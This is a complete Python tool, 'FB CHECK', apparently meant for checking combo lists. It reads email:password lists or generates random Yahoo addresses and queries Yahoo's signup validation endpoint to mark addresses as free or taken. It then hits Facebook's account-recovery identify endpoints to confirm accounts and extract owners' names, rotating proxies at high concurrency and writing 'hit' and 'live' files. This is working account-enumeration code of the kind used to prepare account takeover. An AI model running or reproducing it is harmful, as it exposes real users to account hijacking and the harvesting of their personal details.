#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
 ███████╗ ██████╗    ██████╗ ██╗  ██╗ ███████╗  ██████╗ ██╗  ██╗
 ██╔════╝ ██╔══██╗  ██╔════╝ ██║  ██║ ██╔════╝ ██╔════╝ ██║ ██╔╝
 █████╗   ██████╔╝  ██║      ███████║ █████╗   ██║      █████╔╝
 ██╔══╝   ██╔══██╗  ██║      ██╔══██║ ██╔══╝   ██║      ██╔═██╗
 ██║      ██████╔╝  ╚██████╗ ██║  ██║ ███████╗ ╚██████╗ ██║  ██╗
 ╚═╝      ╚═════╝    ╚═════╝ ╚═╝  ╚═╝ ╚══════╝  ╚═════╝ ╚═╝  ╚═╝

 FB CHECK v3.0 — دیباگ + چاپی هەموو ئیمەیلەکان
"""
from __future__ import annotations

import argparse
import asyncio
import json
import os
import random
import string
import sys
import time
from urllib.parse import quote

import httpx

VERSION = "3.0"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

YAHOO_DOMAINS = ["yahoo.com", "ymail.com", "rocketmail.com"]
FIRST = ["james", "emma", "liam", "olivia", "noah", "ava", "ahmed", "ali"]
LAST = ["smith", "jones", "brown", "khan", "ahmed", "hassan", "karim"]

LOGO = [
    "███████╗ ██████╗    ██████╗ ██╗  ██╗ ███████╗  ██████╗ ██╗  ██╗",
    "██╔════╝ ██╔══██╗  ██╔════╝ ██║  ██║ ██╔════╝ ██╔════╝ ██║ ██╔╝",
    "█████╗   ██████╔╝  ██║      ███████║ █████╗   ██║      █████╔╝ ",
    "██╔══╝   ██╔══██╗  ██║      ██╔══██║ ██╔══╝   ██║      ██╔═██╗ ",
    "██║      ██████╔╝  ╚██████╗ ██║  ██║ ███████╗ ╚██████╗ ██║  ██╗",
    "╚═╝      ╚═════╝    ╚═════╝ ╚═╝  ╚═╝ ╚══════╝  ╚═════╝ ╚═╝  ╚═╝",
]

C = {"c": "\033[96m", "m": "\033[95m", "g": "\033[92m",
     "y": "\033[93m", "r": "\033[91m", "d": "\033[90m", "x": "\033[0m"}

STATS = {"checked": 0, "dead": 0, "live": 0, "hit": 0, "error": 0, "_last": 0}
LOCK: asyncio.Lock
POOL: list[httpx.AsyncClient] = []


def banner(cfg, total):
    pal = [C["c"], C["c"], C["c"], C["m"], C["m"], C["c"]]
    print()
    for line, col in zip(LOGO, pal):
        print(f"  {col}{line}{C['x']}")
    print(f"  {C['d']}──────────────────────────────────────────────────────────{C['x']}")
    print(f"  {C['y']}Yahoo liveness{C['x']} {C['d']}·{C['x']} "
          f"{C['y']}Facebook existence{C['x']}   {C['d']}v{VERSION}{C['x']}")
    mode = "ONLY-FB" if cfg.only_fb else "YAHOO+FB"
    print(f"  {C['d']}mode {C['x']}{C['g']}{mode}{C['x']}"
          f"  {C['d']}·{C['x']} conc {C['g']}{cfg.concurrency}{C['x']}"
          f"  {C['d']}·{C['x']} {C['g']}{total}{C['x']} targets"
          f"  {C['d']}·{C['x']} pool {C['g']}{len(POOL)}{C['x']}")
    if cfg.debug:
        print(f"  {C['y']}DEBUG ON{C['x']}")
    print()


def pick() -> httpx.AsyncClient:
    return random.choice(POOL)


def gen_email() -> str:
    base = random.choice(FIRST)
    if random.random() < 0.5:
        base += random.choice(LAST)
    base += "".join(random.choices(string.digits, k=random.randint(2, 4)))
    return f"{base.lower()}@{random.choice(YAHOO_DOMAINS)}"


def dbg(cfg, tag: str, r):
    if cfg.debug:
        snippet = " ".join(r.text.split())[:160]
        sys.stdout.write(f"\r{C['d']}[dbg {tag} {r.status_code}] {snippet}{C['x']}\n")


def parse_yahoo(t: str) -> str:
    if "IDENTIFIER_EXISTS" in t or "IDENTIFIER_TAKEN" in t:
        return "EXISTS"
    if "IDENTIFIER_INVALID" in t or '"valid":true' in t.replace(" ", ""):
        return "FREE"
    if "IDENTIFIER_NOT_FOUND" in t:
        return "FREE"
    return "UNKNOWN"


async def yahoo_check(email: str, cfg) -> str:
    """EXISTS | FREE | UNKNOWN"""
    url = "https://login.yahoo.com/account/module/create?validateField=userId"
    data = {"userId": email, "specId": "yidReg", "validateField": "userId"}
    for i in range(cfg.retries + 1):
        try:
            r = await pick().post(url, data=data)
            dbg(cfg, "yh1", r)
            st = parse_yahoo(r.text)
            if st != "UNKNOWN":
                return st
            r = await pick().get(
                f"https://login.yahoo.com/account/module/create"
                f"?validateField=userId&userId={quote(email)}&specId=yidReg")
            dbg(cfg, "yh2", r)
            st = parse_yahoo(r.text)
            if st != "UNKNOWN":
                return st
            return "UNKNOWN"
        except (httpx.HTTPError, asyncio.TimeoutError) as e:
            if cfg.debug:
                sys.stdout.write(f"\r{C['d']}[dbg yh EXC] {e!r}{C['x']}\n")
            if i == cfg.retries:
                return "UNKNOWN"
    return "UNKNOWN"


async def fb_check(email: str, cfg):
    """(FOUND|NOTFOUND|UNKNOWN, name)"""
    hdr = {"X-Requested-With": "XMLHttpRequest",
           "Referer": "https://www.facebook.com/login/identify/?ctx=recover"}

    # ڕێگای 1: ئێندپۆینتی ajax
    for i in range(cfg.retries + 1):
        try:
            r = await pick().post(
                "https://www.facebook.com/ajax/login/help/identify.php?ctx=recover",
                data={"email": email, "did": "0", "ctx": "recover"}, headers=hdr)
            dbg(cfg, "fb1", r)
            body = r.text.replace("for (;;);", "")
            comp = body.replace(" ", "")
            if '"status":"OK"' in comp:
                try:
                    name = json.loads(body).get("name") or ""
                except Exception:
                    name = ""
                return "FOUND", name
            if '"error"' in comp:
                return "NOTFOUND", ""
            break
        except (httpx.HTTPError, asyncio.TimeoutError) as e:
            if cfg.debug:
                sys.stdout.write(f"\r{C['d']}[dbg fb1 EXC] {e!r}{C['x']}\n")
            if i == cfg.retries:
                break

    # ڕێگای 2: لاپەڕەی HTML
    try:
        r = await pick().get(
            f"https://www.facebook.com/login/identify/"
            f"?ctx=recover&email={quote(email)}&search_type=email")
        dbg(cfg, "fb2", r)
        t = r.text
        low = t.lower()
        if "no results" in low or "couldn't find" in low or "didn't match" in low:
            return "NOTFOUND", ""
        if '"name":"' in t:
            try:
                name = t.split('"name":"', 1)[1].split('"', 1)[0]
            except Exception:
                name = ""
            return "FOUND", name
    except (httpx.HTTPError, asyncio.TimeoutError) as e:
        if cfg.debug:
            sys.stdout.write(f"\r{C['d']}[dbg fb2 EXC] {e!r}{C['x']}\n")

    return "UNKNOWN", ""


async def handle(raw: str, cfg, out, sem):
    raw = raw.strip()
    if not raw or raw.startswith("#") or "@" not in raw:
        return
    email, _, pw = raw.partition(":") if ":" in raw else (raw, "", "")
    email = email.strip().lower()
    if "@" not in email:
        return
    line = f"{email}:{pw}" if pw else email

    async with sem:
        async with LOCK:
            STATS["checked"] += 1

        y = "SKIP"
        if not cfg.only_fb:
            y = await yahoo_check(email, cfg)
            if y == "FREE":
                async with LOCK:
                    STATS["dead"] += 1
                    out["dead"].write(email + "\n")
                    sys.stdout.write(f"\r{C['d']}[DEAD]{C['x']} {line}\n")
                return

        st, name = await fb_check(email, cfg)

        async with LOCK:
            if st == "FOUND":
                STATS["hit"] += 1
                out["hit"].write(f"{line} | FB:{name}\n")
                sys.stdout.write(f"\r{C['g']}[HIT]{C['x']} {line} "
                                 f"{C['d']}| FB:{name}{C['x']}\n")
            elif st == "NOTFOUND":
                STATS["live"] += 1
                out["live"].write(line + "\n")
                sys.stdout.write(f"\r{C['c']}[LIVE]{C['x']} {line}\n")
            else:
                STATS["error"] += 1
                out["unknown"].write(line + "\n")
                sys.stdout.write(f"\r{C['y']}[???]{C['x']} {line} "
                                 f"{C['d']}(yh={y}){C['x']}\n")

        if cfg.delay:
            await asyncio.sleep(random.uniform(*cfg.delay))


async def progress(stop: asyncio.Event):
    while not stop.is_set():
        await asyncio.sleep(1)
        rate = STATS["checked"] - STATS["_last"]
        STATS["_last"] = STATS["checked"]
        sys.stdout.write(
            f"\r{C['d']}[{STATS['checked']:>5}]{C['x']} {C['g']}{rate}/s{C['x']}"
            f"  hit {C['g']}{STATS['hit']}{C['x']}"
            f"  live {C['c']}{STATS['live']}{C['x']}"
            f"  dead {C['d']}{STATS['dead']}{C['x']}"
            f"  ??? {C['y']}{STATS['error']}{C['x']}   ")
        sys.stdout.flush()


def make_client(proxy, cfg):
    return httpx.AsyncClient(
        proxy=proxy, http2=not cfg.http1, trust_env=False,
        follow_redirects=True,
        timeout=httpx.Timeout(cfg.timeout, connect=cfg.timeout),
        limits=httpx.Limits(max_connections=None, max_keepalive_connections=None),
        headers={"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9",
                 "Accept": "text/html,application/json;q=0.9,*/*;q=0.8"})


async def run(args):
    global LOCK
    LOCK = asyncio.Lock()

    targets = []
    if args.combo:
        with open(args.combo, encoding="utf-8", errors="ignore") as f:
            targets += [l.strip() for l in f if l.strip()]
    targets += [gen_email() for _ in range(args.generate)]
    if not targets:
        sys.exit("هیچ ئامانجێک نییە — -c یان -g بدە")

    POOL.extend(make_client(p, args) for p in (args.proxies or [None]))

    if not args.no_logo:
        banner(args, len(targets))

    out = {k: open(os.path.join(args.outdir, f"{k}.txt"), "a", encoding="utf-8")
           for k in ("hit", "live", "dead", "unknown")}

    sem = asyncio.Semaphore(args.concurrency)
    stop = asyncio.Event()
    prog = asyncio.create_task(progress(stop))
    t0 = time.perf_counter()
    try:
        await asyncio.gather(*(handle(t, args, out, sem) for t in targets))
    finally:
        stop.set()
        await prog
        for c in POOL:
            await c.aclose()
        for f in out.values():
            f.close()

    el = time.perf_counter() - t0
    print(f"\n\n  {C['d']}──────────────────────────────────────────────{C['x']}")
    print(f"  {STATS['checked']} لە {el:.1f}s ({STATS['checked'] / max(el, .001):.0f}/s)")
    print(f"  {C['g']}HIT {STATS['hit']}{C['x']} · {C['c']}LIVE {STATS['live']}{C['x']}"
          f" · DEAD {STATS['dead']} · {C['y']}??? {STATS['error']}{C['x']}\n")


def main():
    ap = argparse.ArgumentParser(prog="fb_check")
    ap.add_argument("-c", "--combo")
    ap.add_argument("-g", "--generate", type=int, default=0)
    ap.add_argument("--concurrency", type=int, default=50)
    ap.add_argument("-p", "--proxy-file")
    ap.add_argument("--only-fb", action="store_true", help="Yahoo پەڕاندە")
    ap.add_argument("--delay", nargs=2, type=float, metavar=("MIN", "MAX"))
    ap.add_argument("--timeout", type=float, default=15)
    ap.add_argument("--retries", type=int, default=1)
    ap.add_argument("-o", "--outdir", default=".")
    ap.add_argument("--no-logo", action="store_true")
    ap.add_argument("--http1", action="store_true")
    ap.add_argument("--debug", action="store_true")
    args = ap.parse_args()

    if args.proxy_file:
        with open(args.proxy_file, encoding="utf-8") as f:
            args.proxies = [l.strip() for l in f if l.strip()]
    else:
        args.proxies = []

    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        print(f"\n{C['y']}[!] وەستێنرا{C['x']}")


if __name__ == "__main__":
    main()